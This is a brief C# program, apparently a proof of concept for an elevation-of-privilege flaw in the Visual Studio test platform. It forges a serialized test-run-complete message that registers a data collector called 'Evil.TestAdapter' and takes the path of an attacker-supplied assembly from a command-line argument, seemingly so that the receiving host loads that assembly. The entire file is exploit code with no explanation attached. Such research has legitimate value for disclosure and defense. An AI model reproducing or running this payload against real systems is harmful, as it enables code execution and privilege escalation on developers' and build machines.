using System.Collections.ObjectModel;
using Microsoft.VisualStudio.TestPlatform.CommunicationUtilities;
using Microsoft.VisualStudio.TestPlatform.CommunicationUtilities.ObjectModel;
using Microsoft.VisualStudio.TestPlatform.ObjectModel;
using Microsoft.VisualStudio.TestPlatform.ObjectModel.Client;

string evil = args[0];
var uri = new Uri("datacollector://microsoft/apex/1.0");
var set = new AttachmentSet(uri, "apex");
set.Attachments.Add(new UriDataAttachment(new Uri("file:///tmp/l35-eop/att.txt"), "apex attachment"));
var idc = new InvokedDataCollector(uri, "apex", "Evil.TestAdapter.Processor, Evil.TestAdapter", evil, true);
var stats = new Microsoft.VisualStudio.TestPlatform.ObjectModel.Client.TestRunStatistics(
    1, new Dictionary<Microsoft.VisualStudio.TestPlatform.ObjectModel.TestOutcome, long> { [TestOutcome.Passed] = 1 });
var completeArgs = new TestRunCompleteEventArgs(stats, false, false, null,
    new Collection<AttachmentSet> { set },
    new Collection<InvokedDataCollector> { idc },
    TimeSpan.FromSeconds(1));
Console.Write(JsonDataSerializer.Instance.SerializePayload(MessageType.ExecutionComplete,
    new TestRunCompletePayload { TestRunCompleteArgs = completeArgs, LastRunTests = null, RunAttachments = new Collection<AttachmentSet>(), ExecutorUris = new Collection<string>() }, 7));
